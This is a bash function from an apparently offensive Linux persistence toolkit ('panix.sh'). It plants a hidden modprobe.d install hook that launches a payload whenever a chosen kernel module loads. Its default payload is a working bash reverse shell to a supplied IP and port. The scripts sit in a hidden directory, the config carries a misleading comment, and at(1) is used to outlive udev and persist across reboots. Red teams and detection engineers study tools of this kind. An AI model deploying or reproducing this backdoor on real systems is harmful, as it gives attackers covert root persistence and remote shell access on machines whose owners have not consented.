setup_modprobe() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""
	local target_module=""

	# modprobe.d install hook persistence.
	#
	# Abuses modprobe's "install" directive to execute a payload whenever
	# a kernel module is loaded. The "install" command overrides modprobe's
	# default behavior: instead of simply inserting the module, it runs
	# the specified command (which loads the real module, then the payload).
	#
	# Key constraint: on modern systemd (255+), systemd-modules-load and
	# kmod dependency loading SKIP install directives. Only the modprobe
	# binary and udev's direct module probing honor them. Therefore we
	# must hook a module that udev loads directly (a hardware driver),
	# NOT a dependency module.
	#
	# The module auto-detects a hardware driver loaded by udev by
	# finding "top-level" modules in lsmod (modules that no other
	# module depends on). These are the ones udev probes directly.
	#
	# The install hook uses at(1) for proxy execution to escape udev's
	# worker cgroup (which gets killed after the worker exits).
	#
	# Root only: /etc/modprobe.d/ is owned by root.
	#
	# Cross-distro: works on all Linux systems with modprobe/udev.
	#
	# MITRE: T1547.006 (Boot or Logon Autostart Execution: Kernel Modules)

	usage_modprobe() {
		echo "Usage: ./panix.sh --modprobe [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "  --module <module>                  Target kernel module (optional, auto-detected)"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "  --module <module>                  Target kernel module (optional, auto-detected)"
		echo "--help|-h                          Show this help message"
		echo ""
		echo "Requires: at(1) and a running atd (payload is queued via 'at now')"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--module )
				shift
				target_module="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo apt install at && sudo systemctl enable --now atd   # required"
				echo "sudo ./panix.sh --modprobe --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--default (specific module):"
				echo "sudo ./panix.sh --modprobe --default --ip 10.10.10.10 --port 1337 --module dummy"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --modprobe --custom --payload '/tmp/backdoor.sh'"
				echo ""
				echo "Trigger: sudo modprobe <module>   (use same name as --module / auto-detect)"
				exit 0
				;;
			--help|-h )
				usage_modprobe
				exit 0
				;;
			* )
				echo "Invalid option for --modprobe: $1"
				echo "Try './panix.sh --modprobe --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# Root check
	if ! check_root; then
		echo "Error: This technique requires root privileges."
		echo "/etc/modprobe.d/ is owned by root."
		exit 1
	fi

	# Check modprobe is available
	if ! command -v modprobe &>/dev/null; then
		echo "Error: modprobe is not installed or not in PATH."
		exit 1
	fi

	# Validate arguments
	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --modprobe --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --modprobe --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --modprobe --help' for more information."
			exit 1
		fi
		payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "Error: --payload must be specified when using --custom."
		echo "Try './panix.sh --modprobe --help' for more information."
		exit 1
	fi

	# The install hook relies on at(1)/atd to proxy payload execution out of
	# udev's worker cgroup. Without atd, the hook may run but the payload is
	# killed when the udev worker exits — triggers appear to succeed silently.
	if ! command -v at &>/dev/null; then
		echo "[-] Error: at(1) is not installed."
		echo "    The modprobe install hook queues the payload via atd; without it,"
		echo "    modprobe will succeed but the reverse shell will not run."
		echo ""
		echo "[*] Install and start atd, then re-run setup:"
		echo "    Debian/Ubuntu: sudo apt install at && sudo systemctl enable --now atd"
		echo "    RHEL/CentOS:   sudo yum install at && sudo systemctl enable --now atd"
		exit 1
	fi

	local atd_active=0
	if command -v systemctl &>/dev/null; then
		if systemctl is-active atd &>/dev/null || systemctl is-active at &>/dev/null; then
			atd_active=1
		fi
	elif pgrep -x atd &>/dev/null; then
		atd_active=1
	fi

	if [[ $atd_active -eq 0 ]]; then
		echo "[-] Error: atd is not running."
		echo "    The payload is submitted with 'echo script | at now' — if atd is"
		echo "    stopped, jobs are queued but never executed."
		echo ""
		echo "[*] Start atd, then re-run setup:"
		echo "    sudo systemctl enable --now atd"
		exit 1
	fi

	echo "[+] at(1) and atd are available (required for payload execution)"

	# Helper: modules commonly used for lab tests but never autoloaded on boot
	is_manual_test_module() {
		case "$1" in
			dummy|loop|nvloop|veth|tun|tap|bonding|dummy_hcd|rfkill)
				return 0
				;;
		esac
		return 1
	}

	# Helper: true if module looks like a top-level hardware driver udev may probe
	is_hardware_driver_module() {
		local mod="$1"
		local mod_hyphen="${mod//_/-}"
		for bus_drivers in /sys/bus/*/drivers; do
			if [[ -d "${bus_drivers}/${mod}" ]] || [[ -d "${bus_drivers}/${mod_hyphen}" ]]; then
				return 0
			fi
		done
		return 1
	}

	# Helper: check if a module is builtin (returns 0 if builtin)
	is_builtin_module() {
		local mod="$1"
		local filename
		filename=$(modinfo -F filename "$mod" 2>/dev/null)
		[[ "$filename" == "(builtin)" ]] && return 0
		return 1
	}

	# ================================================================
	# Step 1: Auto-detect a suitable kernel module to hook
	# ================================================================
	# We need a TOP-LEVEL module — one that udev probes DIRECTLY, not
	# a dependency pulled in by another module.
	#
	# Why: kmod only processes install directives for directly-probed
	# modules. Dependencies are loaded via kmod_module_insert_module()
	# which skips install commands entirely.
	#
	# Detection strategy:
	#   1. Parse lsmod to find which modules are listed as dependencies
	#      (they appear in column 4+ of other modules' rows)
	#   2. Modules NOT in any dependency list are "top-level" — these
	#      are the ones udev probes directly for hardware
	#   3. Among top-level modules, prefer ones bound to a bus driver
	#      (confirmed hardware driver loaded by udev)

	if [[ -z "$target_module" ]]; then
		echo "[*] Detecting top-level hardware driver modules..."

		# Build set of all modules that appear as dependencies
		local dep_modules
		dep_modules=$(lsmod 2>/dev/null | awk 'NR>1 && NF>3 {
			for(i=4; i<=NF; i++) {
				n=split($i, a, ",")
				for(j=1; j<=n; j++) if (a[j] != "") print a[j]
			}
		}' | sort -u)

		# Find top-level modules (not in dependency set)
		local top_level_modules=()
		while IFS= read -r mod; do
			if ! echo "$dep_modules" | grep -qx "$mod"; then
				top_level_modules+=("$mod")
			fi
		done < <(lsmod 2>/dev/null | awk 'NR>1 {print $1}')

		if [[ ${#top_level_modules[@]} -eq 0 ]]; then
			echo "[-] Error: Could not find any top-level modules."
			echo "    Specify one with --module <module>."
			exit 1
		fi

		# Among top-level modules, find ones bound to a bus driver
		# (these are hardware drivers loaded by udev on boot)
		for mod in "${top_level_modules[@]}"; do
			for bus_drivers in /sys/bus/*/drivers; do
				# Driver names may use hyphens where module names use underscores
				local mod_hyphen="${mod//_/-}"
				if [[ -d "${bus_drivers}/${mod}" ]] || [[ -d "${bus_drivers}/${mod_hyphen}" ]]; then
					target_module="$mod"
					echo "[*] Found hardware driver: $mod (bound to $(basename $(dirname $bus_drivers)) bus)"
					break 2
				fi
			done
		done

		# Fallback: pick the first top-level module that isn't a known
		# non-udev module (crypto helpers, virtual subsystems, etc.)
		if [[ -z "$target_module" ]]; then
			local skip_patterns="^(crypto|algif|ghash|polyval|sha|aes|crc|cmac|ecb|cbc)"
			for mod in "${top_level_modules[@]}"; do
				if ! echo "$mod" | grep -qE "$skip_patterns"; then
					target_module="$mod"
					echo "[*] Selected top-level module: $mod"
					break
				fi
			done
		fi

		# Last resort: first top-level module
		if [[ -z "$target_module" ]]; then
			target_module="${top_level_modules[0]}"
		fi

		echo "[*] Auto-detected target module: $target_module"
	else
		# Validate the specified module
		if is_builtin_module "$target_module"; then
			echo "[-] Error: Module '$target_module' is BUILTIN."
			echo "    Builtin modules are never loaded via modprobe."
			echo "    Check loadable modules with: lsmod"
			exit 1
		fi

		# Warn if the module is a dependency (install hook won't fire via udev)
		local dep_check
		dep_check=$(lsmod 2>/dev/null | awk 'NR>1 && NF>3 {
			for(i=4; i<=NF; i++) {
				n=split($i, a, ",")
				for(j=1; j<=n; j++) if (a[j] != "") print a[j]
			}
		}' | sort -u)
		if echo "$dep_check" | grep -qx "$target_module"; then
			echo "[!] Warning: '$target_module' is loaded as a DEPENDENCY of another module."
			echo "[!] On modern systems, install directives do NOT fire for dependency loads."
			echo "[!] The hook will work for manual 'modprobe $target_module' calls but"
			echo "[!] may NOT fire automatically on boot."
			echo "[!] Prefer a top-level hardware driver module for reliable boot persistence."
		fi

		if ! modinfo "$target_module" &>/dev/null && ! lsmod 2>/dev/null | grep -q "^${target_module}[[:space:]]"; then
			echo "[!] Warning: Module '$target_module' not found."
		fi
		echo "[*] Target kernel module: $target_module"
	fi

	local boot_autoload_likely=0
	if is_manual_test_module "$target_module"; then
		boot_autoload_likely=0
	elif is_hardware_driver_module "$target_module"; then
		# Top-level bus-bound driver — udev may modprobe it on boot
		boot_autoload_likely=1
	fi

	echo ""
	if [[ $boot_autoload_likely -eq 1 ]]; then
		echo "[*] Boot trigger: possible — udev may load ${target_module} during hardware init"
		echo "    (install hooks are skipped by systemd-modules-load on systemd 255+)"
	else
		echo "[!] Boot trigger: NO — nothing autoloads '${target_module}' on reboot"
		if is_manual_test_module "$target_module"; then
			echo "    '${target_module}' is useful for lab testing only (manual modprobe)."
		else
			echo "    This module is not a top-level hardware driver bound to a bus."
		fi
		echo "    The hook runs only when something invokes: modprobe ${target_module}"
		echo "    For reboot persistence, omit --module and let PANIX auto-detect a driver,"
		echo "    or pick a top-level module from: lsmod + ls /sys/bus/*/drivers/"
	fi

	# ================================================================
	# Step 2: Create the payload script + hook
	# ================================================================
	# The install hook fires inside udev's worker cgroup. Background
	# processes there get killed when the worker exits. To survive:
	#   - Primary: use at(1) for proxy execution (runs under atd's cgroup)
	#   - Fallback: systemd-run --scope (own transient cgroup)
	#   - Last resort: raw setsid fork (may be killed)
	#
	# The payload itself waits for network since udev fires before
	# networking is up.

	local payload_dir="/usr/local/lib/.panix"
	local payload_script="${payload_dir}/.modprobe-payload"
	local hook_script="${payload_dir}/.modprobe-hook"

	mkdir -p "$payload_dir"

	# The payload script: waits for network, then executes
	cat > "$payload_script" << PAYLOAD_EOF
#!/bin/sh
# Wait for network (up to 120s)
i=0
while [ \$i -lt 60 ]; do
    ip route show default 2>/dev/null | grep -q . && break
    sleep 2
    i=\$((i + 1))
done
sleep 3
${payload} # PANIX
PAYLOAD_EOF

	chmod 0755 "$payload_script"
	echo "[+] Created payload script: $payload_script"

	# The hook script: called by modprobe's install directive.
	# Uses at(1) for proxy execution to escape udev's worker cgroup.
	cat > "$hook_script" << HOOK_EOF
#!/bin/sh
if command -v at >/dev/null 2>&1; then
    echo "${payload_script}" | at now 2>/dev/null
elif command -v systemd-run >/dev/null 2>&1; then
    systemd-run --quiet --no-block --scope ${payload_script} 2>/dev/null
else
    setsid ${payload_script} </dev/null >/dev/null 2>&1 &
fi
exit 0
HOOK_EOF

	chmod 0755 "$hook_script"
	echo "[+] Created hook script: $hook_script"

	# ================================================================
	# Step 3: Create the modprobe.d configuration
	# ================================================================

	local modprobe_conf="/etc/modprobe.d/panix.conf"

	if [[ -f "$modprobe_conf" ]] && ! grep -q "# PANIX" "$modprobe_conf" 2>/dev/null; then
		cp "$modprobe_conf" "${modprobe_conf}.panix.bak"
		echo "[*] Backed up existing config: ${modprobe_conf}.panix.bak"
	fi

	cat > "$modprobe_conf" << CONF_EOF
# System module configuration
# Ensures proper initialization sequence for ${target_module}
install ${target_module} /sbin/modprobe --ignore-install ${target_module} ; ${hook_script} # PANIX
CONF_EOF

	chmod 0644 "$modprobe_conf"
	echo "[+] Created modprobe config: $modprobe_conf"

	# ================================================================
	# Step 4: Validate
	# ================================================================

	echo "[*] Validating modprobe configuration..."
	local modprobe_output
	modprobe_output=$(modprobe --show-depends "$target_module" 2>&1)
	if [[ $? -eq 0 ]] || echo "$modprobe_output" | grep -q "install"; then
		echo "[+] Modprobe config validation passed."
	else
		echo "[!] Warning: modprobe --show-depends reported unexpected output."
	fi

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] modprobe.d install hook persistence established!"
	echo "[*] Config:          $modprobe_conf"
	echo "[*] Hook script:     $hook_script"
	echo "[*] Payload script:  $payload_script"
	echo "[*] Target module:   $target_module"
	echo "[*] Proxy exec:      at(1) → atd cgroup (survives udev cleanup)"
	echo "[*] Hook fallback:   systemd-run → setsid (only if at unavailable at trigger time)"
	echo ""
	if [[ $boot_autoload_likely -eq 1 ]]; then
		echo "[*] How it works (boot path):"
		echo "    1. udev probes hardware and may invoke modprobe ${target_module}"
		echo "    2. kmod runs the install directive in /etc/modprobe.d/"
		echo "    3. Hook queues the payload via at(1) under atd's cgroup"
		echo "    4. Payload waits for network, then callbacks"
	else
		echo "[*] How it works (manual path only for this module):"
		echo "    1. Reboot alone does NOT load ${target_module} — hook will not run"
		echo "    2. sudo modprobe ${target_module} invokes the install directive"
		echo "    3. Hook queues the payload via at(1) under atd's cgroup"
		echo "    4. Payload waits for network, then callbacks"
	fi
	echo ""
	echo "[*] Lab trigger (always works if atd is running):"
	echo "    sudo modprobe -r ${target_module} 2>/dev/null; sudo modprobe ${target_module}"
	echo ""
	echo "[*] Caveats:"
	echo "    - Requires at(1) and atd — setup fails without them; payload will not run otherwise"
	echo "    - install hooks fire only when modprobe loads the module — not on every reboot"
	echo "    - --module dummy / loop: manual modprobe test only, not boot persistence"
	echo "    - systemd-modules-load (modules-load.d) skips install directives on systemd 255+"
	echo "    - Dependency module loads also skip install hooks on modern kmod"
}
